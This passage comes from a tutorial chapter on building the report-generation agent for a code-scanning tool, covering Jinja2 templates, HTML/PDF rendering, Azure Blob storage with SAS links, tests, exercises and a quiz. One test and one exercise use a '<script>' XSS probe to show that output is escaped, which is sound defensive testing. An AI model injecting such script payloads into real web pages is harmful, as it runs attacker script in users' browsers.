     {{ r.scope.files_skipped | length }} not LLM-analysed. Scan complete: {{ "yes" if r.scope.complete else "NO" }}.</p>
  {% if r.scope.tool_errors %}<p class="warn">Tool errors: {% for t, e in r.scope.tool_errors | dictsort %}{{ t }} ({{ e }}) {% endfor %}</p>{% endif %}
  <p>Limits: {% for k, v in r.scope.limits | dictsort %}{{ k }}={{ v }} {% endfor %}</p>
  <p>Knowledge sources: {{ r.meta.knowledge_sources | join(", ") or "none" }}</p>
</section>

<section id="s3"><h2>3. Findings overview</h2>
  <table><thead><tr><th>Severity</th>{% for c in ["vulnerability","bug","error","code_smell"] %}<th>{{ c }}</th>{% endfor %}<th>Total</th></tr></thead>
  <tbody>{% for s in ["critical","major","minor","info"] %}<tr><td>{{ badge(s) }}</td>
    {% for c in ["vulnerability","bug","error","code_smell"] %}<td>{{ r.summary.by_severity_category[s][c] }}</td>{% endfor %}
    <td>{{ r.summary.by_severity[s] }}</td></tr>{% endfor %}</tbody></table>
  <p>New {{ r.summary.new }} · existing {{ r.summary.existing }} · fixed {{ r.summary.fixed }} · suppressed {{ r.summary.suppressed }}</p>
  <h3>Top risky files</h3><ol>{% for path, score in r.summary.top_files %}<li><code>{{ path }}</code> (score {{ score }})</li>{% endfor %}</ol>
</section>

<section id="s4"><h2>4. Detailed findings</h2>
  {% for f in r.findings %}{{ finding_card(f) }}{% else %}<p>No findings.</p>{% endfor %}
</section>

<section id="s5"><h2>5. Suppressed findings</h2>
  {% for s in r.suppressed %}<p><code>{{ s.finding.file_path }}:{{ s.finding.start_line }}</code> {{ s.finding.title }}
    · {{ s.decision }} by {{ s.decided_by }} on {{ s.decided_at }}{% if s.reason %} · {{ s.reason }}{% endif %}</p>
  {% else %}<p>None.</p>{% endfor %}
</section>

<section id="s6"><h2>6. Dependency and secret scan</h2>
  <p>Dependencies: {{ r.dependencies | join(", ") or "none" }} · Secrets (masked): {{ r.secrets | join(", ") or "none" }}</p>
</section>

<section id="s7"><h2>7. Code quality</h2><p>{{ r.code_quality | length }} code smells: {{ r.code_quality | join(", ") or "none" }}</p></section>

<section id="s8"><h2>8. Recommendations</h2>
  <p><strong>Fix first:</strong> {{ r.recommendations.fix_first | join(", ") or "nothing blocking" }}</p>
  <p><strong>Fix next:</strong> {{ r.recommendations.fix_next | join(", ") or "none" }}</p>
  <p><strong>Backlog:</strong> {{ r.recommendations.backlog | join(", ") or "none" }}</p>
</section>

<section id="s9"><h2>9. Validation record</h2>
  <p>Report Validator: <strong>{{ r.validation.status }}</strong> after {{ r.validation.attempts }} attempt(s).</p>
  <ul>{% for c in r.validation.checks %}<li>{{ c }}</li>{% endfor %}</ul>
</section>

<section id="appendix"><h2>Appendix</h2>
  <p>Limitations: {{ r.limitations | join(" ") or "none recorded" }}. The full JSON export is stored next to this report as <code>report.json</code>.</p>
  {% if r.fixed_since_last_scan %}<h3>Fixed since last scan</h3><ul>{% for x in r.fixed_since_last_scan %}<li><code>{{ x.file_path }}</code> {{ x.title }}</li>{% endfor %}</ul>{% endif %}
</section>
{% endblock %}
```

(If you want cross-links from sections 6 to 8 back to section 4, link with `<a href="#{{ id }}">{{ id }}</a>`, since each finding card has `id="{{ f.id }}"`.)

### 5.5 Rendering

```python
# services/report_agent/render.py
from __future__ import annotations

from pathlib import Path

from jinja2 import Environment, FileSystemLoader, StrictUndefined

from services.report_agent.models import Report

TEMPLATES = Path(__file__).parent / "templates"


def _risk_class(rating: str) -> str:
    return f"risk-{rating}"


def make_env() -> Environment:
    env = Environment(
        loader=FileSystemLoader(TEMPLATES),
        autoescape=True,
        undefined=StrictUndefined,
        trim_blocks=True,
        lstrip_blocks=True,
    )
    env.filters["risk_class"] = _risk_class
    return env


def render_html(report: Report, env: Environment | None = None) -> str:
    return (env or make_env()).get_template("report.html").render(r=report, meta=report.meta)


def _no_network_fetcher(url: str, *args, **kwargs):
    if url.startswith("data:"):
        from weasyprint import default_url_fetcher

        return default_url_fetcher(url, *args, **kwargs)
    raise ValueError(f"blocked fetch: {url[:60]}")


def render_pdf(html_text: str) -> bytes:
    """WeasyPrint; raises if the library or its system dependencies are missing."""
    from weasyprint import HTML  # imported lazily: optional on Windows dev machines

    return HTML(string=html_text, url_fetcher=_no_network_fetcher).write_pdf()
```

> **(version-sensitive)** The `url_fetcher` signature has changed across WeasyPrint versions; check `pip show weasyprint` against its API docs. If you do not need a custom fetcher, omit it: the HTML is self-contained anyway.

### 5.6 Storage

```python
# services/report_agent/storage.py
from __future__ import annotations

from datetime import datetime, timedelta, timezone

from azure.storage.blob import BlobSasPermissions, ContentSettings, generate_blob_sas

from common.azure_clients import blob_service_client
from common.config import get_settings

CONTENT_TYPES = {
    "json": "application/json; charset=utf-8",
    "html": "text/html; charset=utf-8",
    "pdf": "application/pdf",
}


def _safe_segment(s: str) -> str:
    return "".join(ch if ch.isalnum() or ch in "-_." else "_" for ch in s)[:100]


def store_report(repo: str, scan_id: str, artefacts: dict[str, bytes]) -> dict[str, str]:
    """Upload report.{json,html,pdf}; return blob names (not URLs)."""
    s = get_settings()
    svc = blob_service_client(s)
    container = svc.get_container_client(s.report_container)
    names = {}
    for ext, data in artefacts.items():
        name = f"{_safe_segment(repo)}/{_safe_segment(scan_id)}/report.{ext}"
        container.upload_blob(
            name, data, overwrite=True, content_settings=ContentSettings(content_type=CONTENT_TYPES[ext])
        )
        names[ext] = name
    return names


def sas_link(blob_name: str, hours: int = 24) -> str:
    s = get_settings()
    svc = blob_service_client(s)
    start = datetime.now(timezone.utc) - timedelta(minutes=5)
    expiry = start + timedelta(hours=hours)
    perm = BlobSasPermissions(read=True)
    if s.storage_connection_string:  # local dev: account-key SAS
        sas = generate_blob_sas(
            svc.account_name,
            s.report_container,
            blob_name,
            account_key=svc.credential.account_key,
            permission=perm,
            start=start,
            expiry=expiry,
        )
    else:  # Entra ID: user delegation SAS
        key = svc.get_user_delegation_key(key_start_time=start, key_expiry_time=expiry)
        sas = generate_blob_sas(
            svc.account_name,
            s.report_container,
            blob_name,
            user_delegation_key=key,
            permission=perm,
            start=start,
            expiry=expiry,
        )
    return f"{svc.url.rstrip('/')}/{s.report_container}/{blob_name}?{sas}"
```

`_safe_segment` prevents a repository name such as `../other` from producing surprising blob paths. Blob names are not filesystem paths, but predictable naming is still part of least surprise and of retention rules.

### 5.7 The agent entry points

The orchestrator (Phase 8) calls two operations, in order, with the Report Validator between them:

```python
# services/report_agent/agent.py
from __future__ import annotations

from datetime import datetime, timezone

from common.logging import get_logger
from services.report_agent.builder import build_report
from services.report_agent.models import Meta, Report, ValidationRecord
from services.report_agent.render import render_html, render_pdf
from services.report_agent.storage import sas_link, store_report

log = get_logger("report")


def build(
    validation_result,
    scan_result,
    *,
    repo: str,
    scan_id: str,
    commit: str | None = None,
    branch: str | None = None,
    mode: str = "full",
    previous=None,
    tools=None,
    settings=None,
) -> Report:
    """build_report A2A skill: returns the JSON draft (not yet rendered or stored)."""
    meta = Meta(
        scan_id=scan_id,
        repo=repo,
        commit=commit,
        branch=branch,
        mode=mode,
        generated_at=datetime.now(timezone.utc),
        tools=tools or {},
        model_deployment=settings.chat_deployment if settings else "chat",
        prompt_versions={
            "scanner": scan_result.prompt_version,
            "validator": validation_result.prompt_version,
        },
    )
    limits = (
        {
            "MAX_FILES": settings.max_files,
            "MAX_TOKENS_PER_FILE": settings.max_tokens_per_file,
            "SCAN_TIMEOUT_SECONDS": settings.scan_timeout_seconds,
        }
        if settings
        else {}
    )
    return build_report(
        validated=validation_result.validated,
        suppressed=validation_result.suppressed,
        scan=scan_result,
        meta=meta,
        previous=previous,
        limits=limits,
    )


def publish(report: Report, validation: ValidationRecord, *, with_pdf: bool = True) -> dict[str, str]:
    """Called only after the Report Validator approved the draft."""
    report = report.model_copy(update={"validation": validation})
    html = render_html(report)
    artefacts = {"html": html.encode("utf-8")}
    if with_pdf:
        try:
            artefacts["pdf"] = render_pdf(html)
            report.meta.pdf_status = "ok"
        except Exception as exc:  # PDF is a convenience format; record the failure visibly
            report.meta.pdf_status = f"unavailable: {type(exc).__name__}"
            log.warning("pdf_render_failed reason=%s", type(exc).__name__)
    artefacts["json"] = report.model_dump_json(indent=2).encode("utf-8")
    names = store_report(report.meta.repo, report.meta.scan_id, artefacts)
    return {ext: sas_link(name) for ext, name in names.items()}
```

Why render after validation? The validation record (section 9) belongs in the published report, and the HTML is generated from the approved JSON, so they cannot disagree. Note that `report.meta.pdf_status` is set before JSON is serialised, so the JSON records whether a PDF exists.

### 5.8 Tests (no Azure needed)

```python
# tests/test_report_builder.py
from datetime import datetime, timezone
from types import SimpleNamespace

from common.models import Finding
from services.report_agent.builder import assign_ids, build_report
from services.report_agent.models import Meta
from services.report_agent.render import render_html


def F(**kw):
    base = dict(
        id="x",
        category="vulnerability",
        severity="major",
        title="t",
        file_path="app/a.py",
        start_line=1,
        end_line=1,
        evidence="e",
        explanation="x",
        suggested_fix="f",
    )
    return Finding(**{**base, **kw})


SCAN = SimpleNamespace(
    files_total=3, files_llm_analysed=["app/a.py"], files_skipped=[], tool_errors={}, complete=True
)
META = Meta(
    scan_id="s1",
    repo="seeded_repo",
    generated_at=datetime(2026, 12, 14, tzinfo=timezone.utc),
    model_deployment="chat",
)


def test_ids_are_stable_and_ordered_by_severity_path_line():
    fs = [
        F(severity="minor", file_path="b.py"),
        F(severity="critical", file_path="z.py"),
        F(severity="critical", file_path="a.py", start_line=9, end_line=9),
    ]
    ids = [(f.id, f.severity.value, f.file_path) for f in assign_ids(fs)]
    assert ids == [
        ("CG-0001", "critical", "a.py"),
        ("CG-0002", "critical", "z.py"),
        ("CG-0003", "minor", "b.py"),
    ]
    assert [f.id for f in assign_ids(list(reversed(fs)))] == ["CG-0001", "CG-0002", "CG-0003"]


def test_summary_counts_match_details_and_tags():
    old = F(evidence="old code", title="old")
    gone = F(evidence="removed", title="gone", file_path="app/gone.py")
    r = build_report(
        validated=[old, F(evidence="new code", severity="critical")],
        suppressed=[],
        scan=SCAN,
        meta=META,
        previous=[old, gone],
    )
    assert r.summary.total == len(r.findings) == 2
    assert sum(r.summary.by_severity.values()) == r.summary.total
    assert sorted(f.tag for f in r.findings) == ["existing", "new"]
    assert [x.title for x in r.fixed_since_last_scan] == ["gone"]
    assert r.summary.risk_rating == "critical"


def test_secrets_are_masked_everywhere():
    s = F(
        rule_id="gitleaks:generic-api-key",
        cwe="CWE-798",
        evidence="token = 'ghp_abcdefghijklmnop'",
        explanation="Hard-coded token 'ghp_abcdefghijklmnop' found",
    )
    r = build_report(validated=[s], suppressed=[], scan=SCAN, meta=META)
    html = render_html(r)
    assert "abcdefghijklmnop" not in r.model_dump_json() and "abcdefghijklmnop" not in html


def test_evidence_is_html_escaped():
    x = F(evidence="html = '<script>alert(1)</script>'")
    html = render_html(build_report(validated=[x], suppressed=[], scan=SCAN, meta=META))
    assert "<script>alert(1)</script>" not in html and "&lt;script&gt;" in html
```

```powershell
pytest -q tests/test_report_builder.py
```

### 5.9 Producing the sample reports

After scanner and validator runs (Phase 5 · Skill 3 and Phase 6 · Skill 1), a local script can produce files without Blob Storage, for the Phase 14 deliverables:

```python
# scratch_report.py
from pathlib import Path

# ... load ScanResult and ValidationResult from evaluation/results/*.json ...
report = build(validation_result, scan_result, repo="seeded_repo", scan_id="local-1", settings=get_settings())
html = render_html(report)
Path("out").mkdir(exist_ok=True)
Path("out/report.html").write_text(html, encoding="utf-8")
Path("out/report.json").write_text(report.model_dump_json(indent=2), encoding="utf-8")
```

Open `out/report.html` in a browser. Then check readability against the five-minute goal: can a developer find the blocking findings in the first screen?

---

## 6. Hands-on exercises

### Exercise 1 (warm-up): Jinja2 in ten lines

**Goal:** render a list of three findings into an HTML table with a template string, first with `autoescape=False`, then `True`, where one evidence contains `<b>bold</b>`.

**You're done when** you can show both outputs and explain the difference.

<details><summary>Answer</summary>

Without autoescape the browser renders bold text (markup was interpreted); with it, the literal `<b>bold</b>` is shown, encoded as `&lt;b&gt;`. Replace `<b>` with `<script>` and you have XSS.
</details>

### Exercise 2: Inheritance and macros

**Goal:** create `base.html`, `macros.html` and a minimal `report.html` that shows section 1 and section 4 using `finding_card`.

**You're done when** changing the footer in `base.html` changes the rendered report, and each finding card has an anchor `id`.

<details><summary>Hint</summary>

`{% extends "base.html" %}` must be the first tag in the child template. Macros are imported with `{% from "macros.html" import finding_card %}`.
</details>

### Exercise 3: Stable ids test

**Goal:** write a property-style test: shuffle 50 random findings 20 times and assert that `assign_ids` returns the same `(id, fingerprint)` pairs every time.

**You're done when** the test passes and fails if you remove `title` from the sort key while two findings share severity, path and lines.

<details><summary>Solution sketch</summary>

Use `random.Random(seed).shuffle(copy)` and compare `[(f.id, f.fingerprint) for f in assign_ids(copy)]` across shuffles. Generate a few deliberate ties.
</details>

### Exercise 4: Masking audit

**Goal:** create findings with secrets in each text field (title, evidence, explanation, suggested fix), plus one suppressed secret finding. Build and render.

**You're done when** a test greps JSON and HTML for the raw secret and finds nothing, and the masked prefix (`ghp_****` or `abcd****`) is present.

<details><summary>Hint</summary>

If the suppressed entry leaks, you forgot to sanitise suppressed findings (the builder does `_sanitise(s.finding)`).
</details>

### Exercise 5: PDF

**Goal:** produce `out/report.pdf` with WeasyPrint (in Docker, or on Windows with its dependencies) or Playwright. Add the print CSS from section 3.8.

**You're done when** findings do not split across pages, long code lines wrap, and page numbers show.

<details><summary>Windows notes</summary>

If `import weasyprint` fails with a missing library (`libgobject` or `pango`), follow the WeasyPrint Windows installation instructions (MSYS2 and Pango), or run in a `python:3.11-slim` container with the apt packages. Alternatively switch `render_pdf` to Playwright locally, behind the same function signature.
</details>

### Exercise 6: Blob upload and SAS

**Goal:** upload the three files with `store_report` and open the HTML through `sas_link`, once with Entra ID (blank `STORAGE_CONNECTION_STRING`) and once with a connection string (if you have one locally).

**You're done when** both paths work and a link with an expired SAS (set `hours=0`) returns 403.

<details><summary>Troubleshooting</summary>

`AuthorizationPermissionMismatch`: assign Storage Blob Data Contributor to your user on the account (`az role assignment create --assignee <your-upn> --role "Storage Blob Data Contributor" --scope <storage-account-id>`) and wait a few minutes for propagation. `get_user_delegation_key` failing: same role; and you must be using an Entra credential, not a key.
</details>

### Exercise 7 (project level): The full report for the seeded repo

**Goal:** generate JSON, HTML and PDF for the seeded repository from real scanner and validator output, store them in Blob Storage, and print the links.

**You're done when** all 9 sections render, counts in section 3 equal the number of cards in section 4, secrets are masked, and the files are under `reports/seeded_repo/<scan_id>/`.

<details><summary>Guidance</summary>

The Report Validator (next skill) will check these properties automatically; doing it by eye now tells you what the checks must catch.
</details>

---

## 7. Common mistakes and troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| Code shows as rendered HTML in the report | Autoescape off, or `| safe` used | `autoescape=True`; remove `| safe` |
| `UndefinedError` while rendering | `StrictUndefined` caught a typo or missing field | Fix the template or the model (good: it was a silent bug) |
| `TemplateNotFound` | Loader path relative to the working directory | Build the path from `Path(__file__).parent / "templates"` |
| `TemplateSyntaxError` on `{{` in CSS or code | Literal braces in a template file | Keep CSS free of `{{`; put code in variables, not in templates |
| ids change between runs | Sorting on unstable keys | Sort by severity rank, path, lines, title |
| Summary counts differ from details | Counts computed from a different list (e.g. before dedupe) | Compute summary from the final `findings` list only |
| Secret visible in HTML | Masking only in JSON, or only in evidence | Mask all text fields in the builder, before both formats |
| `OSError: cannot load library 'libgobject-2.0-0'` | WeasyPrint system libraries missing (Windows) | Install dependencies, use Docker, or use Playwright |
| PDF code lines cut off | `pre` without wrapping | `white-space: pre-wrap; word-break: break-word` |
| 403 uploading to Blob | Missing data-plane role | Storage Blob Data Contributor; management roles like Owner are not enough |
| SAS link 403 immediately | Clock skew, or wrong container/blob name | Start time 5 minutes in the past; check names |

---

## 8. Self-check quiz

1. What is the canonical report format, and why?
2. In what order are `CG-` ids assigned, and why must the order be stable?
3. Why do sections 6 and 7 reference findings by id?
4. What does autoescaping convert, and what attack does it stop?
5. Why is `| safe` forbidden on LLM-generated explanations?
6. What does `StrictUndefined` change?
7. What is server-side template injection, and how does CodeGuardian avoid it?
8. Name three places a secret could leak into a report.
9. How are new, existing and fixed computed?
10. Give two reasons to prefer WeasyPrint for the container, and one reason to use Playwright on Windows.
11. Why is the report rendered *after* the Report Validator approves the JSON?
12. Which Azure role does the identity need to upload blobs and create user delegation SAS links?
13. Why is a user delegation SAS preferred over an account-key SAS?
14. What should happen if PDF rendering fails?

<details><summary>Answers</summary>

1. JSON (the Pydantic `Report`): it is what the validator checks and what the other formats are rendered from.
2. Severity (highest first), then path, then line (then end line and title for ties). Developers and evaluations refer to ids; unstable ids cause confusion and noisy diffs.
3. One copy of each finding means counts and content cannot diverge.
4. `< > & " '` to HTML entities; stored XSS via repository content.
5. Explanations can echo repository text and can be influenced by prompt injection to contain HTML/JS.
6. Undefined variables raise errors instead of rendering as empty strings.
7. Using data as a template, which can execute expressions; templates only come from trusted files and data is always passed as variables.
8. Evidence, explanation, suggested fix, title, suppressed entries, logs.
9. Fingerprint sets: new = current − previous; existing = current ∩ previous; fixed = previous − current.
10. WeasyPrint: smaller image, no JavaScript engine, good print CSS. Playwright: works on Windows without installing Pango.
11. So the validation record is included and the HTML/PDF are generated from approved data, so they cannot disagree with JSON.
12. Storage Blob Data Contributor.
13. No account key is used or stored; it is tied to an Entra identity and limited lifetime, and can be revoked by revoking delegation keys.
14. Store JSON and HTML, record `pdf_status` as unavailable with a reason, log it; do not change the gate decision.
</details>

---

## 9. Interview / design-review questions

**Q1. "Why not have the LLM write the report? It writes good prose."**

<details><summary>Model answer</summary>

Because a report is mostly facts that must be exact: ids, counts, locations, severities, scope. Those are computed in code and validated. The LLM can contribute prose (an executive paragraph, friendlier wording of recommendations) derived from code-computed numbers, clearly scoped, and checked by the Report Validator's judgement checks. Letting it generate the whole report would reintroduce hallucinated counts and paths, which the project's design principle forbids.
</details>

**Q2. "How do you guarantee the HTML, PDF and JSON agree?"**

<details><summary>Model answer</summary>

One source of truth: the `Report` model. HTML is rendered from it by a template that only displays fields, PDF is rendered from that HTML, and JSON is the model's dump. Nothing is computed in templates. Rendering happens after validation. A cheap extra check confirms every finding id in JSON appears as an anchor in the HTML.
</details>

**Q3. "Your report shows attacker-controlled code. Walk me through the XSS defences."**

<details><summary>Model answer</summary>

Autoescaping for every variable, no `| safe` on data, code in `<pre><code>`, no JavaScript in the report at all, a CSP meta tag denying scripts and external resources, self-contained HTML (no remote fetches, including in the PDF engine), and tests that render a `<script>` payload and assert it is escaped. For serving, links are short-lived SAS URLs to a private container, optionally with `Content-Disposition: attachment`.
</details>

**Q4. "How would you share reports with developers securely?"**

<details><summary>Model answer</summary>

Private container; read-only user delegation SAS for a single blob with short expiry, generated by a managed identity; URLs not logged. Better for organisations with SSO: serve reports via the orchestrator behind Entra ID authentication, or via a static web front end, and link to that from PRs. Lifecycle rules expire old reports, since they contain code snippets.
</details>

**Q5. "Why WeasyPrint over a headless browser in production?"**

<details><summary>Model answer</summary>

The report is static HTML with print CSS, which WeasyPrint handles well. It adds no JavaScript engine (smaller attack surface when rendering untrusted content), keeps the image smaller and starts quickly. A headless browser is heavier and needs care to disable JS and network. The trade-off is system-library installation, which is easy in Linux containers and awkward on Windows; the interface is wrapped so either engine can be used.
</details>

---

## 10. Glossary

| Term | Meaning |
|---|---|
| Source of truth | The single canonical representation (JSON `Report`) from which other views are derived |
| Jinja2 | Python templating engine |
| Template inheritance | Child templates extend a base template and override named blocks |
| Macro | Reusable template fragment with parameters |
| Filter | Function applied to a value in a template (`value | filter`) |
| Autoescaping | Automatic HTML-encoding of variables in templates |
| XSS | Cross-site scripting: attacker-controlled script running in a victim's browser |
| SSTI | Server-side template injection: data evaluated as a template |
| CSP | Content-Security-Policy: browser rules for what a page may load and run |
| WeasyPrint | Python HTML/CSS-to-PDF engine |
| Playwright | Browser automation library; can print pages to PDF with Chromium |
| SAS | Shared Access Signature: signed URL granting limited access to storage |
| User delegation SAS | SAS signed with a key from Entra ID instead of the account key |
| Fingerprint | Stable identity of a finding across scans |

---

## 11. Further reading (official documentation)

- Jinja2 documentation: https://jinja.palletsprojects.com/
- Jinja2 template designer documentation: https://jinja.palletsprojects.com/en/stable/templates/
- Jinja2 sandbox: https://jinja.palletsprojects.com/en/stable/sandbox/
- WeasyPrint documentation (installation, including Windows): https://doc.courtbouillon.org/weasyprint/stable/
- Playwright for Python, `page.pdf`: https://playwright.dev/python/docs/api/class-page#page-pdf
- Azure Blob Storage client library for Python: https://learn.microsoft.com/azure/storage/blobs/storage-quickstart-blobs-python
- Create a user delegation SAS with Python: https://learn.microsoft.com/azure/storage/blobs/storage-blob-user-delegation-sas-create-python
- Authorize access to blobs with Microsoft Entra ID: https://learn.microsoft.com/azure/storage/blobs/authorize-access-azure-active-directory
- Blob lifecycle management: https://learn.microsoft.com/azure/storage/blobs/lifecycle-management-overview
- OWASP Cross Site Scripting Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html

---

## 12. Next step

Continue with [Phase 6 · Skill 3: Report validation and guardrails](phase6_skill3_report_validation_and_guardrails.md), where you build the agent that checks this report before it is published.
